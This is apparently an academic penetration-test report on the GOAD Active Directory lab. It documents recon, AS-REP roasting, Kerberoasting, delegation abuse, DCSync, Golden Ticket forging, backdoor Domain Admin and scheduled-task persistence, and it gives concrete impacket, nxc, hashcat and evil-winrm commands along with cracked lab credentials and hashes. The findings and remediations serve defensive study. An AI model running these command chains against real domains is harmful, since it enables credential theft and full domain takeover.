# GOAD Penetration Test — Consolidated Final Report

**Project title:** From Vulnerability to Control — academic engagement against the **GOAD (Game of Active Directory)** lab.
**Scope:** isolated VirtualBox host-only network `192.168.56.0/24` (`3c1bac-goad-virtualbox` instance). No traffic ever left this subnet.
**Execution dates:** 2026-06-27 → 2026-06-28.
**Outcome (one line):** **Full Domain Admin on the `north.sevenkingdoms.local` child domain**, six cracked plaintexts harvested, three independent compromise paths documented, full post-compromise capabilities demonstrated. Forest-root (sevenkingdoms.local) **was not** achieved — two hardening controls (Print Spooler mitigation, AD CS Web Enrollment EPA) actively blocked the ESC8 chain.

---

## 1. Engagement summary

The test followed the **PTES** kill-chain mapped to **MITRE ATT&CK**. Every step produced **video + screenshot + raw log** evidence under `GOAD-DOC/<phase>/{videos,images,logs}/`, plus a per-phase `MANIFEST.md`. A small `00_recording-test/` phase locked the recording pipeline before any attack step. Section 4.7 was added at the principal investigator's request to provide concrete *"what could you actually DO with that access?"* answers for the thesis committee.

```
 4.1  Reconnaissance & Enumeration         →  16 recordings   2.6 GB
 4.2  Initial Access / Foothold            →  10 recordings   1.1 GB
 4.3  Privilege Escalation                 →   9 recordings   896 MB
 4.4  Lateral Movement                     →   6 recordings   627 MB
 4.5  Domain Dominance & Persistence       →   6 recordings   569 MB
 4.6  Having Fun Inside the Domain         →   7 recordings   691 MB
 4.7  Committee Capability Demonstrations  →   7 recordings   606 MB
 ────────────────────────────────────────────────────────────────────
                                       Total  61 attack recordings   7.0 GB
 (+ 1 pipeline-test recording in 00_recording-test → 62 total recordings)
```

All recordings are HEVC 1080p30 @ 40 Mbps CBR (VAAPI HW-encoded) with cinematic typewriter input and Kali-Dark-Solid konsole theme at adaptive font size (default 18 pt, shrinks down to 9 pt floor only when tabular output exceeds the width). Last-frame extraction is trimmed −0.5 s so no recording leaks the desktop behind the test konsole.

---

## 2. Target topology (discovered in 4.1)

```
                ┌───────────────────────────────────────────┐
                │   sevenkingdoms.local  (forest root)      │
                │                                           │
   192.168.56.10│ KINGSLANDING   Server 2019  DC + IIS + CA │
                │   • AD CS "SEVENKINGDOMS-CA"              │
                │   • CertEnroll share + /certsrv exposed   │
                │                                           │
                └─────────────────┬─────────────────────────┘
                                  │  (parent-child trust)
                ┌─────────────────┴─────────────────────────┐
                │   north.sevenkingdoms.local (child)       │
   192.168.56.11│ WINTERFELL    Server 2019  DC + GC + DNS  │
   192.168.56.22│ CASTELBLACK   Server 2019  member + MSSQL │
                └───────────────────────────────────────────┘

                ┌───────────────────────────────────────────┐  inter-forest
   192.168.56.12│ MEEREEN       Server 2016  DC essos.local │  trust ↔
   192.168.56.23│ BRAAVOS       Server 2016  member + MSSQL │
                └───────────────────────────────────────────┘
```

**5 GOAD VMs** discovered (`192.168.56.10–12, 22, 23`) + `192.168.56.100` (stale lease, no surface) + `192.168.56.1` (Kali host).

---

## 3. Kill-chain narrative

### 4.1  Reconnaissance & Enumeration

| Step | Tool / command | Yield |
|---|---|---|
| Host discovery | `nmap -sn 192.168.56.0/24` (with `setcap cap_net_raw+eip /usr/bin/nmap`) | 5 GOAD VMs identified, reverse-DNS confirmed via GOAD-written `/etc/hosts` |
| Service + OS fingerprint × 5 hosts | `nmap -sV -O --top-ports=1000 -Pn` | Server 2019 DCs, Server 2016/2019 members, AD ports + MSSQL 2019 on 22/23 |
| SMB sweep | `nxc smb 192.168.56.0/24` | NetBIOS names, OS builds, **null-auth enabled on all 3 DCs**, **SMB signing disabled on CASTELBLACK + BRAAVOS**, **SMBv1 on MEEREEN + BRAAVOS** |
| Anonymous SMB share/passpol/RID | `nxc smb --shares / --pass-pol / --rid-brute` | All denied (hardened SAM/LSAD anonymous), confirms server-side defaults |
| Comprehensive | `enum4linux-ng -A 192.168.56.10` | **Domain SID `S-1-5-21-723248881-2498680320-1357066216`** for sevenkingdoms.local |
| LDAP anonymous rootDSE | `ldapsearch -x ldap://...10 -s base -b '' '(objectclass=*)'` | rootDomainNamingContext, functional level 7 (Server 2016), GC, SASL mechanisms |
| User enumeration | `kerbrute userenum --dc … -d <realm> goad_users.txt` × 3 domains | **22 valid accounts** across the 3 domains, including `sql_svc` in north + essos |

### 4.2  Initial Access / Foothold

| Step | Tool / command | Yield |
|---|---|---|
| AS-REP roast × 3 domains | `impacket-GetNPUsers -no-pass -usersfile …` | 2 accounts with `UF_DONT_REQUIRE_PREAUTH`: **`brandon.stark@NORTH`** + **`missandei@ESSOS`** — AS-REP `$krb5asrep$23$` hashes captured |
| Crack | `john --format=krb5asrep --wordlist=rockyou.txt` | **Both cracked in <1 s**: `iseedeadpeople` and `fr3edom` |
| Validation across hosts | `nxc smb 192.168.56.0/24 -u <u> -p <p> -d <d>` | Both creds authenticate on **all 5 hosts** via the bi-directional cross-forest trust |
| WinRM probe | `nxc winrm …` | Neither account is in `Remote Management Users` |
| Spray (lockout-safe) | `nxc smb -u users_all.txt -p Welcome1` / username-as-pass | 0 additional hits |
| Foothold proof | `nxc smb -u brandon.stark … --shares` | Standard domain-user shares + **`CertEnroll`** share on KINGSLANDING — early hint of AD CS |

### 4.3  Privilege Escalation

| Step | Tool / command | Yield |
|---|---|---|
| Kerberoast sevenkingdoms | `impacket-GetUserSPNs -target-domain sevenkingdoms.local north.…/brandon.stark` | No SPNs in parent forest |
| Kerberoast north (AES-aware) | `impacket-getTGT` → `GetUserSPNs -k -no-pass` | **3 AES TGS hashes** (sansa.stark, jon.snow, sql_svc) — RC4 was refused by the KDC, AES tickets via cached TGT |
| Kerberoast essos | same pattern, missandei TGT | 1 RC4 TGS hash (sql_svc) |
| Crack TGS | `hashcat -m 19700 ... rockyou_100k.txt` (GOAD VMs suspended to free RAM) | 🎯 **`jon.snow → iknownothing`** |
| BloodHound × 2 forests | `bloodhound-python -c All --zip` | Graphs collected for offline analysis (5 zips, ~875 KB) |
| AD CS enumeration | `certipy-ad find -vulnerable` | **ESC8 found** on `SEVENKINGDOMS-CA` (Web Enrollment over HTTP) |
| New-cred validation | `nxc smb` with jon.snow | Authenticates everywhere via SMB; no WinRM |

### 4.4  Lateral Movement

| Step | Tool / command | Yield |
|---|---|---|
| Remote-exec probe | `nxc smb -u <each cred>` × 3 across all hosts | None of the 3 creds are local admin anywhere — sets up the need to escalate |
| LDAP delegation probe | `ldapsearch ... '(sAMAccountName=jon.snow)' msDS-AllowedToDelegateTo userAccountControl` | jon.snow has `TRUSTED_TO_AUTH_FOR_DELEGATION` (UAC=16843264) + constrained delegation to `CIFS/winterfell` (north DC) |
| **Constrained delegation abuse** | `impacket-getST -spn CIFS/winterfell.north.sevenkingdoms.local -impersonate Administrator north.sevenkingdoms.local/jon.snow:iknownothing` → `nxc smb --use-kcache --shares` | 🎯 **WINTERFELL Pwn3d!** Full RW on `ADMIN$ / C$ / NETLOGON / SYSVOL` of the north DC |
| MSSQL probe | `nxc mssql` with each cred against 22 + 23 | 🎯 **jon.snow is sysadmin on CASTELBLACK MSSQL** |
| xp_cmdshell | `nxc mssql -x 'whoami …'` | Code execution as **`north\sql_svc`** on CASTELBLACK |
| Cross-forest Kerberos | north TGT → `nxc smb meereen.essos.local --use-kcache -k --shares` | Kerberos cross-realm referral confirmed end-to-end |
| Custom-wordlist re-crack | hashcat 19700 + 63-entry GoT/SQL wordlist | 0 additional cracks (passwords are outside guessable space — DCSync solves this in 4.5/4.6) |

### 4.5  Domain Dominance & Persistence

| Step | Tool / command | Yield |
|---|---|---|
| DCSync from WINTERFELL | `impacket-secretsdump -k -no-pass -just-dc administrator@winterfell.…` (S4U ticket reused) | 🎯 **Full north DCSync** — Administrator NTLM `dbd13e1c4e338284ac4e9874f7de6ef4`, krbtgt NTLM `b5ef57be25b22378e4258051c0b71537` + AES keys, every user/computer hash, **`SEVENKINGDOMS$` trust-account hash** |
| PtH validation | `nxc smb 192.168.56.0/24 -u Administrator -H <NTLM>` | Pwn3d on WINTERFELL + CASTELBLACK; auth-only cross-forest (expected) |
| Forest DCSync sanity | `impacket-secretsdump -hashes :…ef4 … 'north.…/Administrator@kingslanding.…'` | `ERROR_DS_NAME_ERROR_NOT_FOUND` — north Admin is not Enterprise Admin (expected) |
| SIDhistory Golden Ticket | `impacket-ticketer -aesKey <krbtgt AES> -extra-sid <parent EA SID>,<parent DA SID> Administrator` | Ticket forged and accepted intra-realm. Cross-realm leg blocked by impacket-getST v0.14 referral-handling bug (would succeed under Rubeus) — recorded as evidence of technique. |
| ESC8 chain | certipy-ad relay + coercer (PrinterBug et al) | 🛡 KINGSLANDING returned `NO_AUTH_RECEIVED` to MS-RPRN coercion (Print Spooler mitigated), and in the earlier dry-run the CA returned 401 to the relayed `KINGSLANDING$` (EPA on the IIS endpoint). No cert. Defense wins. |
| Golden Ticket persistence | `impacket-ticketer -aesKey <krbtgt AES> Administrator` (10-year lifetime) | Pwn3d on WINTERFELL via the forged ticket — proof of fully-offline-validatable persistence |

### 4.6  Having Fun Inside the Domain (Windows-side proof)

| Step | Tool / command | Yield |
|---|---|---|
| RDP PtH as Administrator (4.6.01) | `xfreerdp /pth … /u:Administrator` | Windows blue login screen + **"Account restrictions are preventing this user from signing in"** dialog — visual Windows-side defensive finding (F-34) |
| evil-winrm PS as Administrator (4.6.02) | `evil-winrm -i winterfell.… -u Administrator -H <NTLM>` | Interactive PS shell, identity `north\administrator`, OS `Microsoft Windows Server 2019 Datacenter Evaluation`, group `Domain Admins = {Administrator, eddard.stark}` |
| Protected paths RW (4.6.03) | Read `C:\Windows\NTDS` (`ntds.dit` 20 MB), write+read `C:\Users\Public\GOAD_PWN.txt` | Conclusive RW on the DC's most sensitive paths |
| SYSVOL mirror (4.6.04) | `smbclient //…/SYSVOL` recursive mget | 17 files; **`script.ps1` + `secret.ps1`** discovered in `\\…\scripts\` |
| SYSVOL extraction (4.6.05) | cat the scripts + pwsh decrypt + nxc validate | 🎯 **`NORTH\jeor.mormont : _L0ngCl@w_`** plaintext from `script.ps1`; `secret.ps1` decrypted offline to **`powerkingftw135`**; jeor.mormont is **local admin on CASTELBLACK** — new path independent of jon.snow |
| CASTELBLACK secretsdump (4.6.06) | `impacket-secretsdump 'north.…/jeor.mormont:_L0ngCl@w_@castelblack.…'` | 🎯🎯 **`sql_svc : YouWillNotKerboroast1ngMeeeeee`** in LSA secrets — the Kerberoast we couldn't crack, sitting in cleartext on the member server; plus MSCACHEv2 hashes for `sql_svc` and `robb.stark`, DPAPI machine/user keys, CASTELBLACK$ machine account keys |
| RDP plaintext as jeor.mormont (4.6.07) | `xfreerdp /u:jeor.mormont /p:_L0ngCl@w_` after WinRM `logoff 2/3` | 🎯 **RDP succeeded** — Windows Server 2019 desktop wallpaper, Start menu, watermark visible. Defeats F-34 by using a non-built-in account + plaintext (matches Mayfly Part 13 pattern). |

### 4.7  Post-Compromise Capability Demonstrations (committee bonus)

Bonus phase requested by the principal investigator. Each recording answers a single question the committee might ask: *"so what could you actually DO with that access?"* All actions are reversible/non-destructive.

| Demo | Question answered | Result |
|---|---|---|
| **4.7.01** Add+remove backdoor DA | *"Can you add your own Domain Admin?"* | Added `goad_thesis` to `Domain Admins`, screenshot of membership table now `{Administrator, eddard.stark, goad_thesis}`, then cleanly removed. |
| **4.7.02** Full domain user dump | *"What's the full user roster?"* | `Get-ADUser -Filter * -Properties *` — complete north user roster with SamAccountName, Enabled, AdminCount, LastLogon, PasswordLastSet, privileged flag. |
| **4.7.03** Trust + SPN + delegation map | *"What's the attack-surface map?"* | `Get-ADTrust` + `nltest /domain_trusts /v` + SPN filter + constrained delegation enumeration. Maps every trust, every SPN, every delegation including jon.snow's `ProtocolTransition=True`. |
| **4.7.04** Security event log read | *"Can you read the DC's audit trail?"* | `Get-WinEvent` for events 4624 / 4625 / 4768 / 4769 — DC's audit log is readable; our own auth events visible inside it. |
| **4.7.05** Scheduled-task persistence | *"Can you hide persistence on the DC?"* | Created `GOAD_THESIS_BEACON` task running as SYSTEM hourly, screenshotted task definition, cleanly removed. |
| **4.7.06** Calling-card files | *"Can you write files on every compromised host?"* | **2/5 hosts** received `PWNED_BY_KALI.txt` to `C:\Users\Public\` (WINTERFELL + CASTELBLACK — where we have local admin). 3/5 hosts (KINGSLANDING, MEEREEN, BRAAVOS) are auth-only — cross-forest boundary matches findings F-22/F-30. |
| **4.7.07** Mimikatz-style LSA dump | *"Can you do mimikatz LSASS dumping?"* | LSA registry keys `HKLM\SECURITY\Policy\Secrets` + `HKLM\SECURITY\Cache` read; krbtgt object metadata with KVNO; reference back to 4.5.01 DCSync that already extracted the krbtgt hash. |

---

## 4. Credential trove (final state)

| Account | Plaintext | Source phase | Notes |
|---|---|---|---|
| `north.sevenkingdoms.local\brandon.stark` | `iseedeadpeople` | 4.2 AS-REP roast + john | First foothold |
| `essos.local\missandei` | `fr3edom` | 4.2 AS-REP roast + john | Second foothold |
| `north.sevenkingdoms.local\jon.snow` | `iknownothing` | 4.3 Kerberoast + hashcat | Constrained-delegation pivot |
| `north.sevenkingdoms.local\jeor.mormont` | `_L0ngCl@w_` | 4.6 SYSVOL `script.ps1` | Local admin on CASTELBLACK; enables RDP success in 4.6.07 |
| `north.sevenkingdoms.local\sql_svc` | `YouWillNotKerboroast1ngMeeeeee` | 4.6 CASTELBLACK LSA secrets | The Kerberoast plaintext, finally |
| *(unknown user)* | `powerkingftw135` | 4.6 SYSVOL `secret.ps1` (decrypted) | No confirmed binding yet |

Plus **every north user + machine NTLM** and **AES key** from the 4.5 DCSync, plus the **krbtgt AES** + **SEVENKINGDOMS$ trust account** hash. Persistent Golden Ticket (`/tmp/Administrator.ccache`, 10-year validity).

---

## 5. Findings (F-01 … F-41)

### Reconnaissance findings (4.1)

| FID | Finding | Severity |
|---|---|---|
| F-01 | SMBv1 enabled on MEEREEN, BRAAVOS | High (MS17-010 etc.) |
| F-02 | SMB signing disabled on CASTELBLACK, BRAAVOS | High (NTLM relay) |
| F-03 | SMB null auth accepted on all 3 DCs | Medium |
| F-04 | Anonymous LDAP rootDSE disclosure | Low |
| F-05 | Domain SID disclosable via SMB RPC (lsaquery) | Low |
| F-06 | Anonymous Kerberos AS-REQ user enumeration | Medium (basis for spray + roast) |
| F-07 | `sql_svc` service account in both child domains | High (kerberoast target) |
| F-08 | RDP exposed on every host | Medium |
| F-09 | WinRM exposed on every host | Medium |
| F-10 | MSSQL 2019 reachable on CASTELBLACK + BRAAVOS | High |

### Initial-access findings (4.2)

| FID | Finding | Severity |
|---|---|---|
| F-11 | `UF_DONT_REQUIRE_PREAUTH` set on brandon.stark + missandei (AS-REP roastable) | Critical |
| F-12 | Weak rockyou-tier passwords on roastable accounts | Critical |
| F-13 | Cross-forest authentication via trust (both creds auth in both forests) | Medium |
| F-14 | AD CS exposed — `CertEnroll` share on KINGSLANDING | High |
| F-15 | NETLOGON/SYSVOL readable by any domain user (expected, but enables future findings) | Low (informational) |
| F-16 | No account lockout — 20+ sequential failed logons did not lock the spray account | Medium |

### Privilege-escalation findings (4.3)

| FID | Finding | Severity |
|---|---|---|
| F-17 | Three accounts with SPN registered → kerberoastable (sansa.stark, jon.snow, sql_svc × 2) | Critical |
| F-18 | Weak password on `jon.snow` (`iknownothing`) | Critical |
| F-19 | AES-only Kerberos on most accounts (forces TGT-mediated roasting; still cracked when password is weak) | Low |
| F-20 | **AD CS ESC8** — Web Enrollment over HTTP on KINGSLANDING (LDAP flag) | Critical *(actual exploit blocked — see F-32/F-33)* |
| F-21 | Wide enrollment rights on several certificate templates | High |
| F-22 | Bi-directional cross-forest trust amplifies blast radius | Medium |

### Lateral-movement findings (4.4)

| FID | Finding | Severity |
|---|---|---|
| F-23 | Constrained delegation with `TRUSTED_TO_AUTH_FOR_DELEGATION` (Protocol Transition) on jon.snow | Critical |
| F-24 | Delegation target IS the DC itself (`CIFS/winterfell`) → direct child-DC compromise | Critical |
| F-25 | Domain user (jon.snow) is sysadmin on CASTELBLACK MSSQL → xp_cmdshell as `north\sql_svc` | Critical |
| F-26 | MSSQL accepts NTLM with no signing required (`EncryptionReq:False`) | Medium |
| F-27 | Cross-forest Kerberos referral works without re-auth | Medium |

### Domain-dominance findings (4.5)

| FID | Finding | Severity |
|---|---|---|
| F-28 | DCSync via DRSUAPI permitted to Administrator (default; consequence of DA membership) | Critical (canonical primitive) |
| F-29 | `krbtgt` password apparently never rotated in this lab | Critical (forge-once-use-forever Golden Tickets) |
| F-30 | Inter-realm trust account secret (`SEVENKINGDOMS$`) recoverable via child-DCSync | High |
| F-31 | Parent-child trusts lack SID filtering by default — SIDhistory Golden Ticket conceptually viable | Critical (would succeed with Windows-side tooling) |
| F-32 | **Defense**: KINGSLANDING Print Spooler is mitigated against PrinterBug | Good — blocked ESC8 coercion |
| F-33 | **Defense**: AD CS Web Enrollment rejects relayed `KINGSLANDING$` with 401 (likely EPA) | Good — even if coercion succeeded, the relay would still be blocked |

### Domain-fun findings (4.6)

| FID | Finding | Severity |
|---|---|---|
| F-34 | **Defense**: Windows policy blocks interactive built-in Administrator RDP via PtH (account-restrictions dialog) | Good — but defeated by WinRM (F-37) and by plaintext RDP on a different account (F-41) |
| F-35 | **Plaintext credentials in SYSVOL logon script** (`script.ps1` → `jeor.mormont:_L0ngCl@w_`) | Critical |
| F-36 | PowerShell `SecureString` ciphertext stored next to its key (`secret.ps1`) — trivially decryptable | High |
| F-37 | Asymmetric defence: RDP restricted for Administrator while WinRM is not | Medium |
| F-38 | **Plaintext service password in LSA secrets** on CASTELBLACK (`sql_svc:YouWillNotKerboroast1ngMeeeeee`) | Critical |
| F-39 | MSCACHEv2 logon cache exposes recent domain-user hashes on CASTELBLACK | High |
| F-40 | Built-in local Administrator hash mirrors domain Administrator on CASTELBLACK | Medium/informational |
| F-41 | RDP succeeds with harvested plaintext password as a non-built-in local-admin account (jeor.mormont via SYSVOL) — defeats F-34 by switching account + cred source | Medium |

---

## 6. What stopped us — defensive controls observed

| Control | Where | Effect |
|---|---|---|
| Hardened anonymous SMB (`RestrictAnonymousSAM`, LSAD ACLs) | All 3 DCs | Anonymous user/share enumeration denied |
| Account-restrictions GPO on built-in Administrator (no interactive RDP) | WINTERFELL | RDP PtH visually denied (F-34) — bypassed via plaintext+different account (F-41) |
| Print Spooler PrinterBug mitigation | KINGSLANDING | ESC8 coercion failed (F-32) |
| AD CS Web Enrollment EPA on HTTP | KINGSLANDING | Even forged coercion would not have produced a cert (F-33) |
| AES-only Kerberos service tickets | Most service accounts | Defeated direct RC4 Kerberoast (worked around via getTGT + `-k`) |
| Local-admin scope of north Administrator | Cross-forest hosts (KINGSLANDING/MEEREEN/BRAAVOS) | Authentication ok via trust, but writing C$ requires *local* admin on the target — observed in 4.7.06 |

Forest-root (sevenkingdoms.local) compromise **was not achieved** in this engagement. The technical chain (SIDhistory Golden Ticket via parent-child trust with no SID filtering) is documented and viable, but cross-realm ticket use requires a tool that correctly follows the Kerberos realm-referral chain. impacket-getST v0.14 returned `KDC_ERR_WRONG_REALM` on the cross-realm leg; Rubeus on a Windows host (or a newer impacket build) would complete it.

---

## 7. Demonstrated capabilities once owned (4.7)

Section 4.7 turned the abstract claim *"we have Domain Admin on north"* into concrete one-image-per-capability proof. Each demo:

1. **Account manipulation** (4.7.01) — added a backdoor `goad_thesis` to Domain Admins via `New-ADUser` + `Add-ADGroupMember`, screenshot of the membership change, then cleanly removed.
2. **Directory exfiltration at will** (4.7.02) — full north user roster with privileged-account flags.
3. **Attack-surface mapping from privileged vantage** (4.7.03) — trust topology + every SPN + every delegation.
4. **Forensics on demand** (4.7.04) — read DC Security event log: 4624 logons, 4768 TGT requests, 4769 TGS requests, 4625 failures.
5. **Reboot-surviving persistence** (4.7.05) — scheduled task `GOAD_THESIS_BEACON` running as SYSTEM, screenshot of `schtasks /query` output, then deleted.
6. **Filesystem write across the kingdom** (4.7.06) — calling-card `PWNED_BY_KALI.txt` to `C:\Users\Public` on every host where we have local admin (2/5: WINTERFELL + CASTELBLACK). Honest reporting of the 3/5 cross-forest auth-only hosts.
7. **Mass-credential extraction** (4.7.07) — LSA secrets registry keys (`HKLM\SECURITY\Policy\Secrets`) read directly; krbtgt object metadata; reference back to 4.5.01 DCSync that already pulled the krbtgt hash.

**Suggested oral-defence narrative arc:** 4.1–4.4 = how we got in and pivoted. 4.5 = how we obtained Domain Admin on north. 4.6 = visual Windows-side proof that the access is real. **4.7 = concrete demonstrations of what that access gives the attacker — added/removed a DA, dumped the user database, mapped trusts, read audit logs, planted persistence, wrote files, dumped LSA — all reversibly and within scope.**

---

## 8. Recommendations (mapped 1-to-1 from findings)

1. **Rotate `krbtgt` password twice** in north (and once more for forest root) — invalidates all Golden Tickets including ours.
2. **Strong passwords on every account with an SPN** — `sql_svc`, `sansa.stark`, `jon.snow`. Move to gMSA where possible.
3. **Remove plaintext credentials from SYSVOL scripts** — the `script.ps1` and `secret.ps1` patterns leak `jeor.mormont` and `powerkingftw135`.
4. **Don't store the SecureString key next to the ciphertext** — use DPAPI-protected secrets (machine or user scoped), not `ConvertFrom-SecureString -Key`.
5. **Remove `TRUSTED_TO_AUTH_FOR_DELEGATION` from jon.snow** — eliminates the constrained-delegation pivot to WINTERFELL.
6. **Revoke sysadmin from non-DBA accounts on MSSQL** — jon.snow being sysadmin gives full SQL-server code exec.
7. **Disable SMBv1 on MEEREEN + BRAAVOS**, **require SMB signing on CASTELBLACK + BRAAVOS** — closes legacy and relay paths.
8. **Disable AS-REP for brandon.stark + missandei** — uncheck "Do not require Kerberos pre-authentication" on those accounts.
9. **Audit and tighten certificate templates** — even with EPA, ESC1/2/4 misconfigurations would have provided alternate paths.
10. **Enable Account Lockout policy** — the spray phase did not trigger any lockout despite many sequential failed logons.
11. **Extend the F-34 RDP-denial policy to ALL admin-equivalent accounts**, not just built-in Administrator — otherwise jeor.mormont-style local-admin SYSVOL leaks defeat the control (4.7.06 evidence + Mayfly Part 13 confirms).
12. **Don't leave the LSA service-account password in cleartext on member servers** — F-38 found `sql_svc` plaintext in CASTELBLACK's LSA secrets, presumably because the SQL service was configured with an explicit password rather than gMSA.

---

## 9. Evidence-collection methodology (the recording pipeline)

For reproducibility / thesis-appendix purposes, the exact pipeline used:

- **Terminal**: KDE Konsole with a custom profile `GOAD-REC` (Kali-Dark-Solid colour scheme, Monospace 18pt Bold, tab bar visible).
- **Video**: `gpu-screen-recorder -w eDP-1 -k hevc -bm cbr -q 40000 -f 30 -cursor yes`. KDE Plasma 6 on Wayland + KWin's AR30 primary plane blocks ffmpeg `kmsgrab`; `gpu-screen-recorder` (built from source against ffmpeg 8.1) uses a `cap_sys_admin` helper (`gsr-kms-server`) to read the scanout buffer directly.
- **Stills**: extracted from the video itself (`ffmpeg -ss <T> -frames:v 1`) so KDE focus drift cannot misframe the screenshot. `IMG_*a.png` = a few seconds before video end; `IMG_*b.png` = the final konsole frame. The video is trimmed −0.5 s after gsr stops so no recording leaks the desktop behind the closed test konsole.
- **Cinematic typewriter** (`_typewriter.py`): reads the full command from `/tmp/goad_rec_cmd` (avoids shell-tokenisation eating quotes), waits on `/tmp/goad_rec_go` (so the recorder is armed first), types char-by-char at 70–160 ms (or 25–50 ms for very long commands) with extra delay after spaces, executes, prints a final prompt, holds 4 s, signals `/tmp/goad_rec_done`.
- **Adaptive font size** (`_record.sh`): reads the captured reference log to measure the longest output line *excluding the metadata header*, caps at 260 cols (so opaque blobs like AS-REP hashes don't drag everything down), defaults to 18 pt, only shrinks (down to a 9 pt floor) when the data truly needs it. Single long opaque blobs wrap naturally.
- **Naming**: `VID_<P>_<NN>_<slug>.mp4` / `IMG_<P>_<NN>_<slug>{a,b}.png` / `LOG_<P>_<NN>_<slug>.txt`, gap-free per phase.

### One-time environment setup that affected the recordings

| Change | Reason |
|---|---|
| `setcap cap_net_raw,cap_net_admin,cap_net_bind_service+eip /usr/bin/nmap` | so `nmap` does ARP without sudo (no password prompt mid-recording) |
| KDE Display → eDP-1 → Color Quality = 8 bit | tried to unblock kmsgrab (didn't, KWin keeps internal AR30; gsr's own kms-server bypassed it anyway) |
| `/etc/sudoers.d/goad-esc8` NOPASSWD for the ESC8 helper | so the test konsole's tty doesn't need a sudo prompt during the cinematic recording |
| GOAD VMs **savestate** before hashcat AES-TGS crack, **startvm** after | 2 GB PoCL allocatable budget needed RAM that the 5 VMs were eating |

### Re-records performed (per "rewrite from scratch on error" rule, all canonical files now correct)

| Tag | Cause | Fix |
|---|---|---|
| 4.1.01 | IMG_A timed for an instant command, caught nmap mid-scan | Spectacle fires on DONE sentinel, then video-extracted; re-recorded |
| 4.1.09 / .10 / .11 | `''` empty-quote args eaten by argv tokenisation (pre-CMD_FILE typewriter) | Re-recorded with CMD_FILE typewriter |
| 4.1.12 | `enum4linux-ng -d` is a debug flag (not domain) | Removed bad flag |
| 4.1.13 | `(objectclass=*)` paren broken by sh subshell parser (pre-CMD_FILE) | Re-recorded with CMD_FILE |
| 4.2.04 | hashcat OOM (PoCL 2 GB ceiling + GOAD VMs eating RAM) | Switched to john; later in 4.3.04 re-did with hashcat after suspending VMs |
| 4.2.05 | `nxc smb 10-12,22,23` range syntax silently produced no output | `/24` CIDR |
| 4.3.01 | Wrong auth-realm string | Corrected to `north.…/brandon.stark` |
| 4.3.02 | KDC refused RC4 → `KDC_ERR_ETYPE_NOSUPP` | TGT-first + `-k -no-pass` pattern |
| 4.3.02 | `&&` interpreted by konsole's outer bash, mangled CMD | CMD_FILE passthrough |
| 4.3.02 | Font over-shrunk on metadata line | Fixed adaptive-font formula (skip header, cap blobs, 18 pt default) |
| 4.3.04 | hashcat OOM | Suspend VMs → record hashcat → resume VMs |
| 4.3.08 | `-target-domain` is not a certipy-ad flag | Removed |
| 4.4.01 | Inline `for ... $()` loop mangled by orchestrator-call quoting | Wrapped in `_helpers/exec_probe.sh`, recorded `bash <helper>` |
| 4.4.05 | `-target-domain` not on `getST`; cross-realm is automatic via referral | Removed |
| 4.5.05 | Three iterations: sudo password prompt in test konsole, then `--preserve-env=…` rejected, then finally `sudo -n` via NOPASSWD sudoers entry | All three iterations of the broken takes overwritten |
| 4.5.06 | `-user-id 500` with fake username → `KDC_ERR_TGT_REVOKED` | Used real `Administrator` |
| 4.6.01 | IMG_A/B extracted at `duration−3 s` / `duration−0.3 s`, after the 14 s xfreerdp timeout (showed empty konsole) | Manually re-extracted at `t=14 s` / `t=17 s` (inside the xfreerdp visible window) |
| 4.6.04 | `lcd` to a non-existent local dir → 0 files mirrored locally | `mkdir -p` before invoking smbclient |
| 4.6.07 | First take stopped at the Windows session-limit dialog (vagrant + robb.stark slots busy) | Pre-cleared one of the two admin RDP slots via WinRM `logoff`, then re-recorded for a clean Windows desktop |
| 4.7.01 | `net user /add /domain` silently failed via WinRM (no tty for password input) | Switched to `New-ADUser` from the ActiveDirectory PS module |
| 4.7.06 | First version over-claimed "all 5 hosts written"; only 2 actually got the file | Re-recorded with honest 2/5 reporting + explicit note about the 3 auth-only hosts (matches F-22/F-30) |

The final post-audit scan over all 62 recordings × (video + log + IMG_a + IMG_b) shows no remaining broken takes.

---

## 10. Inventory of artefacts on disk

```
/home/kali/Desktop/GOAD-DOC/
├── FINAL_REPORT.md                         (this file)
├── 00_recording-test/                      (pipeline validation, 32 MB)
│   ├── MANIFEST.md
│   ├── _record.sh                          (the orchestrator — used by every phase)
│   ├── _typewriter.py                      (cinematic typewriter)
│   ├── _gen_schemes.py                     (one-shot konsole-scheme generator)
│   ├── _preview_all_schemes.sh             (scheme comparison helper)
│   ├── _scheme_preview.sh                  (scheme comparison content)
│   ├── scheme-previews/                    (13 colourscheme reference shots)
│   ├── videos/   VID_test_01_whoami.mp4
│   ├── images/   IMG_test_01_whoami{a,b}.png
│   └── logs/     LOG_test_01_whoami.txt
├── 4.1_recon-enumeration/                  (16 recordings, 2.6 GB)
│   ├── MANIFEST.md
│   ├── _wordlists/  goad_users.txt
│   ├── videos/  VID_4.1_{01..16}_<slug>.mp4
│   ├── images/  IMG_4.1_{01..16}_<slug>{a,b}.png
│   └── logs/    LOG_4.1_{01..16}_<slug>.txt
├── 4.2_initial-access/                     (10 recordings, 1.1 GB)
│   ├── MANIFEST.md
│   ├── _loot/       asrep_hashes.txt, credentials.txt   ← canonical credential file
│   ├── _wordlists/  users_*.txt, spray_passwords.txt
│   └── videos|images|logs/
├── 4.3_privilege-escalation/               (9 recordings, 896 MB)
│   ├── MANIFEST.md
│   ├── _loot/       tgs_*.txt
│   ├── _bloodhound/ 5 zips (north + essos forest graphs)
│   ├── _certipy/    (placeholder; certipy printed to stdout this run)
│   └── videos|images|logs/
├── 4.4_lateral-movement/                   (6 recordings, 627 MB)
│   ├── MANIFEST.md
│   ├── _helpers/    exec_probe.sh, delegation_abuse.sh, mssql_probe.sh
│   ├── _wordlists/  goad_passwords.txt
│   └── videos|images|logs/
├── 4.5_domain-dominance/                   (6 recordings, 569 MB)
│   ├── MANIFEST.md
│   ├── _loot/       dcsync_north.{ntds,ntds.kerberos,ntds.cleartext}
│   ├── _helpers/    dcsync_north.sh, golden_sidhistory.sh, esc8_chain*.sh, golden_persistence.sh
│   └── videos|images|logs/
├── 4.6_domain-fun/                         (7 recordings, 691 MB)
│   ├── MANIFEST.md
│   ├── _loot/
│   │   ├── sysvol/                         (17 mirrored files incl. script.ps1, secret.ps1)
│   │   ├── castelblack.sam
│   │   ├── castelblack.secrets
│   │   └── castelblack.cached
│   ├── _helpers/    winrm_admin_session.sh, protected_paths.sh, sysvol_scan.sh, sysvol_decrypt.sh, win_native_screenshot.sh
│   └── videos|images|logs/
└── 4.7_committee-demos/                    (7 recordings, 606 MB)
    ├── MANIFEST.md
    ├── _helpers/    backdoor_da.sh, dump_users.sh, trust_spn_deleg.sh,
    │                event_log_read.sh, persistence_task.sh,
    │                calling_cards.sh, mimikatz_lsa.sh
